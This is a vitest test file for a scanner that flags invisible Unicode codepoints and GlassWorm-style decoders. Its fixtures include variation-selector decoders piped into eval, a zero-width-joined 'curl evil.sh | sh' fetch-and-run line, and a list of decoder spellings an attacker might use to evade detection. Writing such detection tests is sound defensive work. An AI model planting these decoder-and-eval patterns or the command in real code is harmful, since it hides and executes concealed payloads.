import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { HardeningScanner, hasStegoRangeLiteral } from '../../src/hardening/scanner';
import type { SecurityFinding } from '../../src/hardening/security-check';
import { getCheckDefinition } from '../../src/hardening/check-definitions';
import * as fs from 'fs/promises';
import * as path from 'path';
import * as os from 'os';

// The tag-range decoder shared by the reconstitution-spelling block and the
// range-literal spelling block below: one reader, ten ways to rebuild a string.
const READER = [
  'function extract(s) {',
  '  const out = [];',
  '  for (let i = 0; i < s.length; i++) {',
  '    const cp = s.codePointAt(i);',
  '    if (cp >= 0xE0100 && cp <= 0xE01EF) out.push(cp - 0xE0100);',
  '  }',
];

const SPELLINGS: Array<[string, string]> = [
  ['mapped-reference', "  return out.map(String.fromCodePoint).join('');"],
  ['array-from', "  return Array.from(out, String.fromCodePoint).join('');"],
  ['bracket-access', "  return String['fromCodePoint'](...out);"],
  ['aliased-binding', '  const rebuild = String.fromCodePoint;\n  return rebuild(...out);'],
  ['destructured', '  const { fromCharCode } = String;\n  return fromCharCode(...out);'],
  ['reflect-apply', '  return Reflect.apply(String.fromCodePoint, String, out);'],
  ['buffer-from', "  return Buffer.from(out).toString('utf-8');"],
  ['text-decoder', '  return new TextDecoder().decode(Uint8Array.from(out));'],
  ['json-unicode-escape', '  return JSON.parse(\'"\' + out.map(c => "\\\\u" + c.toString(16).padStart(4, "0")).join("") + \'"\');'],
  ['indexed-alphabet', "  const A = 'abcdefghijklmnopqrstuvwxyz';\n  return out.map(c => A[c % 26]).join('');"],
];

describe('UNICODE-STEGO checks', () => {
  let scanner: HardeningScanner;
  let tempDir: string;

  beforeEach(async () => {
    scanner = new HardeningScanner();
    tempDir = await fs.mkdtemp(path.join(os.tmpdir(), 'hma-unicode-stego-'));
    // Create a minimal package.json so the scanner can detect project type
    await fs.writeFile(
      path.join(tempDir, 'package.json'),
      JSON.stringify({ name: 'test-project', version: '1.0.0' })
    );
  });

  afterEach(async () => {
    await fs.rm(tempDir, { recursive: true, force: true });
  });

  /**
   * Helper: scan and return only UNICODE-STEGO findings
   */
  async function scanForUnicodeStego(): Promise<SecurityFinding[]> {
    const result = await scanner.scan({ targetDir: tempDir });
    return result.findings.filter((f) => f.checkId.startsWith('UNICODE-STEGO-'));
  }

  describe('UNICODE-STEGO-001: Invisible Codepoint Detection', () => {
    it('detects variation selectors (U+FE00-FE0F) in source files', async () => {
      // Create a .js file with embedded variation selectors
      // U+FE00 = EF B8 80 in UTF-8
      const content = Buffer.concat([
        Buffer.from('const x = "hello'),
        Buffer.from([0xEF, 0xB8, 0x80]), // U+FE00
        Buffer.from([0xEF, 0xB8, 0x8F]), // U+FE0F
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'suspect.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-001');

      expect(stego001.length).toBeGreaterThanOrEqual(1);
      expect(stego001[0].severity).toBe('critical');
      expect(stego001[0].passed).toBe(false);
      expect(stego001[0].file).toBe('suspect.js');
      expect(stego001[0].message).toContain('variation selectors');
    });

    it('detects supplementary variation selectors (U+E0100-E01EF) in source files', async () => {
      // U+E0100 = F3 A0 84 80 in UTF-8
      const content = Buffer.concat([
        Buffer.from('const y = "world'),
        Buffer.from([0xF3, 0xA0, 0x84, 0x80]), // U+E0100
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'tag-chars.ts'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-001');

      expect(stego001.length).toBeGreaterThanOrEqual(1);
      expect(stego001[0].severity).toBe('critical');
      expect(stego001[0].file).toBe('tag-chars.ts');
      expect(stego001[0].message).toContain('supplementary variation selectors or unassigned code points (U+E0100-E01FF)');
    });

    /**
     * #959 — U+E0100-E01EF is the Variation Selectors Supplement and
     * U+E01F0-E01FF is unassigned; the Tags block is U+E0000-E007F, which this
     * check does not read. The finding called U+E0100-E01FF "tag characters".
     * And the default text output renders `guidance`, not `message`, so a
     * guidance that names no type left the reader without the one thing the
     * finding measured.
     */
    it('names the invisible character type it found, in the guidance the text output prints', async () => {
      const cases = [
        ['e0100.js', [0xF3, 0xA0, 0x84, 0x80], 'supplementary variation selectors or unassigned code points (U+E0100-E01FF)'],
        ['zwsp.js', [0xE2, 0x80, 0x8B], 'zero-width characters (U+200B-200D)'],
        ['rlo.js', [0xE2, 0x80, 0xAE], 'bidi overrides (U+202A-202E, U+2066-2069)'],
      ] as const;
      for (const [name, bytes] of cases) {
        await fs.writeFile(
          path.join(tempDir, name),
          Buffer.concat([Buffer.from('const x = "a'), Buffer.from(bytes), Buffer.from('b";\n')])
        );
      }

      const findings = await scanForUnicodeStego();
      for (const [name, , label] of cases) {
        const stego001 = findings.filter(
          (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === name
        );
        expect(stego001.length, name).toBe(1);
        expect(stego001[0].guidance, name).toContain(label);
        expect(stego001[0].message, name).toContain(label);
        expect(stego001[0].message, name).not.toMatch(/tag characters/i);
        expect(stego001[0].guidance, name).not.toMatch(/tag characters/i);
      }
    });

    it('names a range that contains the character it found at U+E01F0-E01FF', async () => {
      // The byte check matches F3 A0 84-87 with any fourth byte, so it reports
      // U+E0100 through U+E01FF; the message range has to reach U+E01FF.
      for (const [name, bytes, codepoint] of [
        ['tag-e01f0.mjs', [0xF3, 0xA0, 0x87, 0xB0], 0xE01F0],
        ['tag-e01ff.mjs', [0xF3, 0xA0, 0x87, 0xBF], 0xE01FF],
      ] as const) {
        await fs.writeFile(
          path.join(tempDir, name),
          Buffer.concat([Buffer.from('const x = "a'), Buffer.from(bytes), Buffer.from('b";\n')])
        );

        const findings = await scanForUnicodeStego();
        const stego001 = findings.filter(
          (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === name
        );

        expect(stego001.length).toBe(1);
        const range = /unassigned code points \(U\+([0-9A-F]+)-([0-9A-F]+)\)/.exec(stego001[0].message);
        expect(range).not.toBeNull();
        expect(parseInt(range![1], 16)).toBeLessThanOrEqual(codepoint);
        expect(parseInt(range![2], 16)).toBeGreaterThanOrEqual(codepoint);
      }
    });

    it('does not flag clean source files', async () => {
      await fs.writeFile(
        path.join(tempDir, 'clean.js'),
        'const x = "hello world";\nconsole.log(x);\n'
      );

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'clean.js'
      );

      expect(stego001.length).toBe(0);
    });

    it('reports only one finding per file even with multiple occurrences', async () => {
      const content = Buffer.concat([
        Buffer.from('const a = "'),
        Buffer.from([0xEF, 0xB8, 0x80]),
        Buffer.from('";\nconst b = "'),
        Buffer.from([0xEF, 0xB8, 0x81]),
        Buffer.from('";\nconst c = "'),
        Buffer.from([0xEF, 0xB8, 0x8F]),
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'multi.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'multi.js'
      );

      expect(stego001.length).toBe(1);
    });

    it('detects zero-width characters (U+200B-200D) in source files', async () => {
      // U+200B = E2 80 8B (zero-width space)
      const content = Buffer.concat([
        Buffer.from('const x = "hello'),
        Buffer.from([0xE2, 0x80, 0x8B]), // U+200B ZWSP
        Buffer.from('world";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'zwsp.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'zwsp.js'
      );

      expect(stego001.length).toBe(1);
      expect(stego001[0].severity).toBe('high'); // zero-width-only is high, not critical
      expect(stego001[0].message).toContain('zero-width');
    });

    it('detects mid-file BOM (U+FEFF) but not start-of-file BOM', async () => {
      // Start-of-file BOM should NOT trigger
      const bomAtStart = Buffer.concat([
        Buffer.from([0xEF, 0xBB, 0xBF]), // BOM at offset 0
        Buffer.from('const x = 1;\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'bom-start.js'), bomAtStart);

      // Mid-file BOM SHOULD trigger
      const bomMidFile = Buffer.concat([
        Buffer.from('const x = "test'),
        Buffer.from([0xEF, 0xBB, 0xBF]), // BOM mid-file
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'bom-mid.js'), bomMidFile);

      const findings = await scanForUnicodeStego();

      const startFindings = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'bom-start.js'
      );
      expect(startFindings.length).toBe(0);

      const midFindings = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'bom-mid.js'
      );
      expect(midFindings.length).toBe(1);
      expect(midFindings[0].message).toContain('mid-file BOM');
    });

    it('detects bidi override characters (U+202A-202E)', async () => {
      // U+202E = E2 80 AE (right-to-left override)
      const content = Buffer.concat([
        Buffer.from('const x = "'),
        Buffer.from([0xE2, 0x80, 0xAE]), // U+202E RLO
        Buffer.from('admin";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'bidi.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'bidi.js'
      );

      expect(stego001.length).toBe(1);
      expect(stego001[0].severity).toBe('critical'); // bidi is critical
      expect(stego001[0].message).toContain('bidi overrides');
    });

    it('detects bidi isolate characters (U+2066-2069)', async () => {
      // U+2066 = E2 81 A6 (left-to-right isolate)
      const content = Buffer.concat([
        Buffer.from('const x = "'),
        Buffer.from([0xE2, 0x81, 0xA6]), // U+2066 LRI
        Buffer.from('test";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'bidi-isolate.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'bidi-isolate.js'
      );

      expect(stego001.length).toBe(1);
      expect(stego001[0].severity).toBe('critical');
    });

    it('zero-width-only files get high severity, not critical', async () => {
      // Only zero-width chars, no bidi/variation/tags
      const content = Buffer.concat([
        Buffer.from('const x = "'),
        Buffer.from([0xE2, 0x80, 0x8C]), // U+200C ZWNJ
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'zwonly.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'zwonly.js'
      );

      expect(stego001.length).toBe(1);
      expect(stego001[0].severity).toBe('high');
    });

    // Written as escapes so this test file carries no invisible codepoints itself.
    const ZWJ = '‍';
    const ZWSP = '​';

    it('does not flag emoji ZWJ sequences or emoji presentation selectors', async () => {
      const emoji = [
        `\u{1F9D1}${ZWJ}\u{1F680}`, // astronaut
        `\u{1F408}${ZWJ}\u{2B1B}`, // black cat
        `\u{1F9D1}\u{1F3FD}${ZWJ}\u{1F680}`, // astronaut, medium skin tone
        `\u{1F3F3}\u{FE0F}${ZWJ}\u{1F308}`, // rainbow flag
        `\u{1F468}${ZWJ}\u{1F469}${ZWJ}\u{1F467}`, // family
        `\u{1F3C3}${ZWJ}\u{2640}\u{FE0F}`, // woman running
        '\u{25B6}\u{FE0F}', // play button
        '\u{2B50}\u{FE0F}', // star
        '\u{00A9}\u{FE0E}', // copyright, text presentation
      ];
      for (const [n, e] of emoji.entries()) {
        await fs.writeFile(
          path.join(tempDir, `emoji-${n}.json`),
          JSON.stringify({ description: `${e} Summary of the best LLM resources.` }, null, 2) + '\n'
        );
      }

      const findings = await scanForUnicodeStego();
      const emojiFindings = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file?.startsWith('emoji-')
      );
      expect(emojiFindings).toEqual([]);
    });

    it('still flags zero-width characters that do not join two emoji', async () => {
      const cases: Record<string, string> = {
        'zwsp-word.js': `const user = "admin${ZWSP}user";\n`,
        'zwj-command.js': `run("cur${ZWJ}l evil.sh | sh");\n`,
        'zwj-emoji-letter.json': `{"d": "\u{1F680}${ZWJ}a"}\n`,
        'zwj-run-between-emoji.json': `{"d": "\u{1F9D1}${ZWJ}${ZWJ}\u{1F680}"}\n`,
        'zwj-trailing-emoji.json': `{"d": "\u{1F9D1}${ZWJ}"}\n`,
      };
      for (const [name, body] of Object.entries(cases)) {
        await fs.writeFile(path.join(tempDir, name), body);
      }

      const findings = await scanForUnicodeStego();
      for (const name of Object.keys(cases)) {
        const hits = findings.filter(
          (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === name
        );
        expect(hits.length, name).toBe(1);
        expect(hits[0].severity, name).toBe('high');
        expect(hits[0].message, name).toContain('zero-width');
      }
    });

    it('still flags variation selectors that do not follow an emoji base', async () => {
      const cases: Record<string, string> = {
        'vs-text-after-letter.json': '{"d": "a\u{FE0E}"}\n',
        'vs-payload-after-emoji.json': '{"d": "\u{1F680}\u{FE0F}\u{FE01}\u{FE02}"}\n',
      };
      for (const [name, body] of Object.entries(cases)) {
        await fs.writeFile(path.join(tempDir, name), body);
      }

      const findings = await scanForUnicodeStego();
      for (const name of Object.keys(cases)) {
        const hits = findings.filter(
          (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === name
        );
        expect(hits.length, name).toBe(1);
        expect(hits[0].severity, name).toBe('critical');
        expect(hits[0].message, name).toContain('variation selectors');
      }
    });

    it('still flags a text presentation selector (U+FE0E) after a digit, # or *', async () => {
      // Only U+FE0F builds a keycap. U+FE0E after a digit has no emoji meaning,
      // and a run of them after digits is the shape of a bit-per-digit payload.
      const cases: Record<string, string> = {
        'vs-text-after-digit.json': '{"d": "0\u{FE0E}"}\n',
        'vs-text-after-hash.json': '{"d": "#\u{FE0E}"}\n',
        'vs-text-after-star.json': '{"d": "*\u{FE0E}"}\n',
        'vs-text-run-after-digits.js':
          'const bits = "0\u{FE0F}0\u{FE0E}0\u{FE0F}0\u{FE0F}0\u{FE0E}0\u{FE0F}0\u{FE0E}0\u{FE0E}";\n',
      };
      for (const [name, body] of Object.entries(cases)) {
        await fs.writeFile(path.join(tempDir, name), body);
      }

      const findings = await scanForUnicodeStego();
      for (const name of Object.keys(cases)) {
        const hits = findings.filter(
          (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === name
        );
        expect(hits.length, name).toBe(1);
        expect(hits[0].severity, name).toBe('critical');
        expect(hits[0].message, name).toContain('variation selectors');
      }
    });
  });

  describe('Expanded file type scanning', () => {
    it('detects invisible codepoints in .py files', async () => {
      const content = Buffer.concat([
        Buffer.from('x = "hello'),
        Buffer.from([0xE2, 0x80, 0x8B]), // U+200B
        Buffer.from('"\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'script.py'), content);

      const findings = await scanForUnicodeStego();
      const pyFindings = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'script.py'
      );
      expect(pyFindings.length).toBe(1);
    });

    it('detects invisible codepoints in .md files', async () => {
      const content = Buffer.concat([
        Buffer.from('# Hello '),
        Buffer.from([0xE2, 0x80, 0xAE]), // U+202E bidi
        Buffer.from('World\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'readme.md'), content);

      const findings = await scanForUnicodeStego();
      const mdFindings = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'readme.md'
      );
      expect(mdFindings.length).toBe(1);
    });

    it('detects invisible codepoints in .yaml files', async () => {
      const content = Buffer.concat([
        Buffer.from('key: "value'),
        Buffer.from([0xE2, 0x80, 0x8D]), // U+200D ZWJ
        Buffer.from('"\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'config.yaml'), content);

      const findings = await scanForUnicodeStego();
      const yamlFindings = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'config.yaml'
      );
      expect(yamlFindings.length).toBe(1);
    });
  });

  describe('UNICODE-STEGO-002: GlassWorm Decoder Pattern', () => {
    it('detects .codePointAt() with variation selector hex literals', async () => {
      const content = [
        'function decode(input) {',
        '  const result = [];',
        '  for (let i = 0; i < input.length; i++) {',
        '    const cp = input.codePointAt(i);',
        '    if (cp >= 0xFE00 && cp <= 0xFE0F) {',
        '      result.push(cp - 0xFE00);',
        '    }',
        '  }',
        '  return String.fromCharCode(...result);',
        '}',
      ].join('\n');
      await fs.writeFile(path.join(tempDir, 'decoder.js'), content);

      const findings = await scanForUnicodeStego();
      const stego002 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-002');

      expect(stego002.length).toBeGreaterThanOrEqual(1);
      // Uncorroborated: this fixture reconstitutes, but nothing here executes the
      // result and the file carries no invisible codepoints. Capability, not malice.
      // The corroborated cases are pinned in the corroboration block below.
      expect(stego002[0].severity).toBe('medium');
      expect(stego002[0].passed).toBe(false);
      expect(stego002[0].file).toBe('decoder.js');
      expect(stego002[0].message).toContain('GlassWorm decoder shape');
    });

    it('detects .codePointAt() with tag character hex literals', async () => {
      const content = [
        'function decode(s) {',
        '  const out = [];',
        '  for (let i = 0; i < s.length; i++) {',
        '    const cp = s.codePointAt(i);',
        '    if (cp >= 0xE0100) { out.push(cp - 0xE0100); }',
        '  }',
        '  return String.fromCodePoint(...out);',
        '}',
      ].join('\n');
      await fs.writeFile(path.join(tempDir, 'decoder-tags.ts'), content);

      const findings = await scanForUnicodeStego();
      const stego002 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-002');

      expect(stego002.length).toBeGreaterThanOrEqual(1);
      expect(stego002[0].file).toBe('decoder-tags.ts');
    });

    // #959: a decoder whose only range literals lie in 0xE01F0-0xE01FF, the
    // unassigned end of the range UNICODE-STEGO-001 reports, was not counted.
    it('detects a decoder whose only range literals are in U+E01F0-E01FF', async () => {
      const content = [
        'function decode(s) {',
        '  const out = [];',
        '  for (let i = 0; i < s.length; i++) {',
        '    const cp = s.codePointAt(i);',
        '    if (cp >= 0xE01F0 && cp <= 0xE01FF) { out.push(cp - 0xE01F0); }',
        '  }',
        '  return String.fromCodePoint(...out);',
        '}',
      ].join('\n');
      await fs.writeFile(path.join(tempDir, 'decoder-unassigned.ts'), content);

      const findings = await scanForUnicodeStego();
      const stego002 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-002' && !f.passed);

      expect(stego002.length).toBe(1);
      expect(stego002[0].file).toBe('decoder-unassigned.ts');
      expect(stego002[0].line).toBe(4);
    });

    // The fixture above used to end `if (cp >= 0xE0100) { return cp; }` with no
    // reconstitution at all, and asserted the check fired on it. That is inspector
    // shaped code, not a decoder, and asserting a finding on it was asserting the
    // false-positive class this check has now been narrowed to exclude. The positive
    // case above keeps the tag-range coverage by reconstituting for real; this
    // negative pins the behaviour that replaced it, so the change is under test in
    // both directions rather than deleted.
    it('does not BLOCK on tag-range code that reads codepoints without reconstituting', async () => {
      const content = [
        'function classify(s) {',
        '  for (let i = 0; i < s.length; i++) {',
        '    const cp = s.codePointAt(i);',
        '    if (cp >= 0xE0100) { return cp; }',
        '  }',
        '}',
      ].join('\n');
      // The filename must not carry an exemption keyword. Named `inspector-tags.ts`
      // this test passed against the PRE-FIX scanner as well, because "inspect" hit
      // the old path regex — a negative case that would have proved nothing.
      const fixtureName = 'tag-range-reader.ts';
      expect(fixtureName).not.toMatch(/analyz|detect|scan|check|inspect|enhanc|stego/i);
      await fs.writeFile(path.join(tempDir, fixtureName), content);

      const findings = await scanForUnicodeStego();
      const stego002 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === fixtureName
      );

      // It is still REPORTED — suppressing it entirely is what dropped 15 working
      // decoders. It is reported at a severity that does not fail a pipeline, and
      // the wording must not claim the file reconstitutes anything, because it does not.
      expect(stego002.length).toBe(1);
      expect(stego002[0].severity).toBe('medium');
      expect(['critical', 'high']).not.toContain(stego002[0].severity);
      expect(stego002[0].description).toContain('reads Unicode variation selector');
      expect(stego002[0].description).not.toContain('reconstitutes');
    });

    it('does not flag .codePointAt() without suspicious hex literals', async () => {
      const content = [
        'function getCodePoint(str) {',
        '  return str.codePointAt(0);',
        '}',
        'console.log(getCodePoint("A")); // 65 = 0x41',
      ].join('\n');
      await fs.writeFile(path.join(tempDir, 'safe-codepoint.js'), content);

      const findings = await scanForUnicodeStego();
      const stego002 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'safe-codepoint.js'
      );

      expect(stego002.length).toBe(0);
    });
  });

  /**
   * UNICODE-STEGO-002 fired at CRITICAL on defensive code: a log sanitiser, in three
   * repositories at once, i.e. on the countermeasure to the attack the check is named
   * after. Measured precision on real-world code was 0/7 and the only true positives
   * ever observed were fixtures written for this check.
   *
   * Two things were wrong and only one of them was the severity. The check consulted a
   * regex over the file PATH, so a rename changed the verdict; that is deleted and the
   * path is no longer read. And an uncorroborated decoder SHAPE was graded CRITICAL,
   * which is what failed the pipelines; that is now MEDIUM unless an execution sink or
   * UNICODE-STEGO-001 corroborates it in the same file.
   *
   * What is deliberately NOT done here is gating the finding on string reconstitution.
   * That was tried for one commit and measured to drop 10 working decoder spellings to
   * no finding at all, because it tests one SPELLING of reconstitution and the attacker
   * picks the spelling. See the "recovered spellings" block below, which pins those
   * cases so the gate cannot come back silently.
   *
   * Red-proof status is stated per test rather than as a blanket claim, because a
   * blanket claim was made here once and was false: the decimal-spelling case was a
   * KNOWN GAP asserting zero, which passed identically against pre-fix code and so
   * proved nothing about this change. Since #467 it asserts the finding, and it fails
   * against any build that reads the range literal by its hex spelling only.
   */
  describe('UNICODE-STEGO-002: the path is not read, and severity is corroborated', () => {
    it('does not BLOCK a log sanitiser that names the ranges it defends against', async () => {
      // Excerpt taken verbatim from csnp/cypres scripts/lib/log-safe.mjs, the file
      // that gate-blocked three repositories. The range table and safeLog are the
      // two things the check reads.
      const content = [
        'const HAZARD_RANGES = [',
        '  [0x0000, 0x001f], // Cc: C0 controls, including NUL, ESC, CR and LF',
        '  [0x007f, 0x009f], // Cc: DEL, then C1. U+009B is a one-character CSI',
        '  [0x00ad, 0x00ad], // Cf: SOFT HYPHEN',
        '  [0x180b, 0x180f], // DI: Mongolian free variation selectors, MVS and FVS4',
        '  [0x200b, 0x200f], // Cf: zero width space, non-joiner, joiner, LRM, RLM',
        '  [0xfe00, 0xfe0f], // DI: VARIATION SELECTOR-1 to -16',
        '  [0xfeff, 0xfeff], // Cf: ZERO WIDTH NO-BREAK SPACE, the BOM',
        '  [0xe0100, 0xe01ef], // DI: VARIATION SELECTOR-17 to -256',
        '];',
        '',
        'export const isLogHazard = (cp) => {',
        '  for (const [lo, hi] of HAZARD_RANGES) if (cp >= lo && cp <= hi) return true;',
        '  return false;',
        '};',
        '',
        'export function safeLog(value) {',
        '  let out = "";',
        '  for (const ch of String(value ?? "")) {',
        '    const cp = ch.codePointAt(0);',
        '    out += isLogHazard(cp) ? "<U+" + cp.toString(16).toUpperCase() + ">" : ch;',
        '  }',
        '  return out;',
        '}',
      ].join('\n');

      // Fixture integrity: this fixture is only a regression test while it still
      // carries the two tokens the check reads. Without these the fixture could drift
      // into passing for the wrong reason and the regression would go silent.
      expect(content).toContain('0xfe00');
      expect(content).toContain('.codePointAt(');
      // It also carries neither corroborator, which is what makes it UNcorroborated.
      // BOTH are asserted so the fixture cannot drift into being corroborated and turn
      // this into a test of something else. An earlier version of this comment claimed
      // both and asserted only the sink.
      expect(content).not.toMatch(/(?:^|[^\w.$])(?:eval|(?:new\s+)?Function)\s*\(/);
      // Written as escape sequences, never as literal characters: a fixture that
      // asserts the ABSENCE of invisible codepoints must not contain any, or it trips
      // UNICODE-STEGO-001 on this very file and corroborates what it denies. Ten raw
      // codepoints were written here once by an editor that rendered the escapes.
      const INVISIBLE = new RegExp(
        '[' +
          '\u200B-\u200D' +   // zero width space, non-joiner, joiner
          '\u202A-\u202E' +   // bidi embedding and override
          '\u2066-\u2069' +   // bidi isolates
          '\uFE00-\uFE0F' +   // variation selectors 1-16
          '\uFEFF' +             // BOM used mid-file
        ']' +
          '|[\u{E0100}-\u{E01EF}]',   // variation selectors 17-256
        'u'
      );
      expect(INVISIBLE.test(content)).toBe(false);
      // Non-vacuity control: a matcher that matched nothing would pass the line above
      // for the wrong reason, which is how this class of assertion usually dies.
      expect(INVISIBLE.test('a\u200Bb')).toBe(true);
      expect(INVISIBLE.test('a\u{E0100}b')).toBe(true);

      await fs.writeFile(path.join(tempDir, 'log-safe.mjs'), content);

      const findings = await scanForUnicodeStego();
      const stego002 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'log-safe.mjs'
      );

      // The point of the fix is that this stops FAILING a pipeline, not that it stops
      // being reported. Reporting it costs a line of output; suppressing it cost 15
      // working decoders. `src/check/verdict.ts` blocks on critical or high only.
      expect(stego002.length).toBe(1);
      expect(stego002[0].severity).toBe('medium');
      expect(['critical', 'high']).not.toContain(stego002[0].severity);
      expect(stego002[0].message).toContain('uncorroborated');
      expect(stego002[0].description).not.toContain('reconstitutes');
    });

    it('does not BLOCK a logging library whose two tokens are hundreds of lines apart', async () => {
      // The check sets two file-global booleans with no AST, no scope and no
      // dataflow, so any file containing both tokens anywhere fired. `consola` and
      // `graphemer` are both real-world false positives of exactly this shape;
      // graphemer's two tokens sit roughly 9,000 lines apart.
      const head = ['export function formatWidth(str) {', '  return str.codePointAt(0);', '}'];
      const filler = Array.from({ length: 400 }, (_, i) => `// unrelated line ${i}`);
      const tail = ['const VARIATION_SELECTOR_START = 0xFE00;', 'export { VARIATION_SELECTOR_START };'];
      const content = [...head, ...filler, ...tail].join('\n');
      await fs.writeFile(path.join(tempDir, 'logger.js'), content);

      const findings = await scanForUnicodeStego();
      const stego002 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'logger.js'
      );

      expect(stego002.length).toBe(1);
      expect(stego002[0].severity).toBe('medium');
      expect(['critical', 'high']).not.toContain(stego002[0].severity);
    });

    it('grades a detection analyzer identically under any filename', async () => {
      // Before this change our own stego analyzer was held clean only by the path
      // regex, which this scanner's own comment called an attacker-controllable weak
      // signal. Copied to a neutral filename it self-flagged. The filename is no
      // longer consulted at all, so the bypass is gone rather than relocated.
      const content = [
        'export function findHiddenCodepoints(source: string): number[] {',
        '  const hits: number[] = [];',
        '  for (let i = 0; i < source.length; i++) {',
        '    const cp = source.codePointAt(i)!;',
        '    if (cp >= 0xFE00 && cp <= 0xFE0F) hits.push(cp);',
        '    if (cp >= 0xE0100 && cp <= 0xE01EF) hits.push(cp);',
        '  }',
        '  return hits;',
        '}',
      ].join('\n');
      expect(content).not.toMatch(/analyz|detect|scan|check|inspect|enhanc|stego/i);

      // The property is that the PATH does not change the verdict, so assert it
      // directly: identical bytes under two filenames, one of which carries an old
      // exemption keyword and one of which does not. A single-filename fixture could
      // only ever show the verdict, never that the filename stopped mattering.
      const neutralName = 'util-helper.ts';
      const exemptName = 'stego-analyzer.ts';
      expect(neutralName).not.toMatch(/analyz|detect|scan|check|inspect|enhanc|stego/i);
      expect(exemptName).toMatch(/analyz|detect|scan|check|inspect|enhanc|stego/i);
      await fs.writeFile(path.join(tempDir, neutralName), content);
      await fs.writeFile(path.join(tempDir, exemptName), content);

      const findings = await scanForUnicodeStego();
      const neutral = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === neutralName
      );
      const exempt = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === exemptName
      );

      expect(neutral.length).toBe(1);
      expect(exempt.length).toBe(1);
      expect(neutral[0].severity).toBe(exempt[0].severity);
      expect(neutral[0].severity).toBe('medium');
      expect(['critical', 'high']).not.toContain(neutral[0].severity);
    });

    it('detects the decimal spelling of a working decoder at the severity of its hex twin', async () => {
      // Was a KNOWN GAP asserting zero (#467). The range literal was a spelling test,
      // so a decoder that writes 917760 instead of 0xE0100 evaded it while doing
      // strictly more than any fixture that fires: it reconstitutes AND executes. The
      // literal is now matched by value; a non-hex spelling counts only as an operand
      // of a comparison, which is what keeps decimal range tables out (see the
      // range-literal spelling block below).
      const content = [
        'function decode(input) {',
        '  const out = [];',
        '  for (let i = 0; i < input.length; i++) {',
        '    const cp = input.codePointAt(i);',
        '    if (cp >= 917760 && cp <= 917999) { out.push(cp - 917760); }',
        '  }',
        '  return String.fromCodePoint(...out);',
        '}',
        'eval(decode(process.argv[2]));',
      ].join('\n');
      const hexTwin = content.replace(/917760/g, '0xE0100').replace(/917999/g, '0xE01EF');
      // Fixture integrity: the twin differs only in spelling, and the decimal file
      // carries no hex literal that could explain a finding on its own.
      expect(hexTwin).not.toBe(content);
      expect(content).not.toMatch(/0x/i);
      await fs.writeFile(path.join(tempDir, 'decimal-decoder.js'), content);
      await fs.writeFile(path.join(tempDir, 'hex-decoder.js'), hexTwin);

      const findings = await scanForUnicodeStego();
      const decimal = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'decimal-decoder.js'
      );
      const hex = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'hex-decoder.js'
      );

      expect(hex.length).toBe(1);
      expect(hex[0].severity).toBe('critical');
      expect(decimal.length).toBe(1);
      expect(decimal[0].severity).toBe(hex[0].severity);
      expect(decimal[0].line).toBe(hex[0].line);
      expect(decimal[0].message).toContain('execution sink');
    });

    it('escalates to critical when the decoded string can reach an execution sink', async () => {
      const content = [
        'function decode(input) {',
        '  const result = [];',
        '  for (let i = 0; i < input.length; i++) {',
        '    const cp = input.codePointAt(i);',
        '    if (cp >= 0xFE00 && cp <= 0xFE0F) { result.push(cp - 0xFE00); }',
        '  }',
        '  return String.fromCharCode(...result);',
        '}',
        'eval(decode(process.argv[2]));',
      ].join('\n');
      await fs.writeFile(path.join(tempDir, 'live-decoder.js'), content);

      const findings = await scanForUnicodeStego();
      const stego002 = findings.filter(
